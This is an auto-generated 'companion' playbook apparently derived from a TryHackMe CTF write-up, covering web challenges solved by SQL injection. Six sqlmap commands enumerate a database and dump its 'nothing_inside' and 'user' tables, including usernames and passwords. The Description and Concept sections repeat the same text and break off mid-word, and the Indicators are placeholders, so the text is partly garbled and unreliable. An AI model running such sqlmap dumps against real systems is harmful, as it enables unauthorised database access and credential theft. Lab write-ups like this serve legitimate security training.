# CTF collection Vol.2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C8933FC5F05EE4DE`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: CTF collection Vol.2.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/CTF%20collection%20Vol.2.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** CTF Collection Vol.2.md
**Difficulty:** 

## Description

Note: All the challenges flag are formatted as <REDACTED_FLAG>, unless stated otherwise* Easter 1 *<REDACTED_FLAG>* (ip/robots.txt /decode from hex) Easter 2 *<REDACTED_FLAG>* (decode from base 64 till get DesKel_secret_base then go to path) Easter 3 *<REDACTED_FLAG>* (gobuster found /login path/view source code) will give me the name of 4 dbs available which one of these is THM_f0und_m3 sqlmap Now let’s dump the tables found two tables nothing_inside and user Let’s see the structure of the nothing_inside table found Easter_4 Only 1 field, let’s dump the table: [23:14:25] [INFO] adjusting time delay to 2 seconds due to good response times <REDACTED_FLAG> select Easter_4 from nothing_inside: '<REDACTED_FLAG>' [23:18:23] [INFO] fetched data logged to tex

## Concept

Note: All the challenges flag are formatted as <REDACTED_FLAG>, unless stated otherwise* Easter 1 *<REDACTED_FLAG>* (ip/robots.txt /decode from hex) Easter 2 *<REDACTED_FLAG>* (decode from base 64 till get DesKel_secret_base then go to path) Easter 3 *<REDACTED_FLAG>* (gobuster found /login path/view source code) will give me the name of 4 dbs available which one of these is THM_f0und_m3 sqlmap Now let’s dump the tables found two tables nothing_inside and user Let’s see the structure of the nothing_inside table found Easter_4 Only 1 field, let’s dump the table: [23:14:25] [INFO] adjusting time delay to 2 seconds due to good response times <REDACTED_FLAG> select Easter_4 from nothing_inside: '<REDACTED_FLAG>' [23:18:23] [INFO] fetched data logged to tex

## Objective

Reproduce the documented solution for CTF collection Vol.2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

gobuster, burpsuite, sqlmap, curl, wget, hashcat, john, cyberchef

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
sqlmap -r request.txt --dbs --batch
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
sqlmap -r request.txt --dbs --batch -D THM_f0und_m3 --tables
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
sqlmap -r request.txt --dbs --batch -D THM_f0und_m3 -T nothing_inside --columns
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
sqlmap -r request.txt --dbs --batch -D THM_f0und_m3 -T nothing_inside -C Easter_4 --sql-query "select Easter_4 from nothing_inside"
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
sqlmap -r request.txt --dbs --batch -D THM_f0und_m3 -T user --columns
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
sqlmap -r request.txt --batch -D THM_f0und_m3 -T user -C username,password --sql-query "select username,password from user"
```

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `CTF collection Vol.2.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/CTF%20collection%20Vol.2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
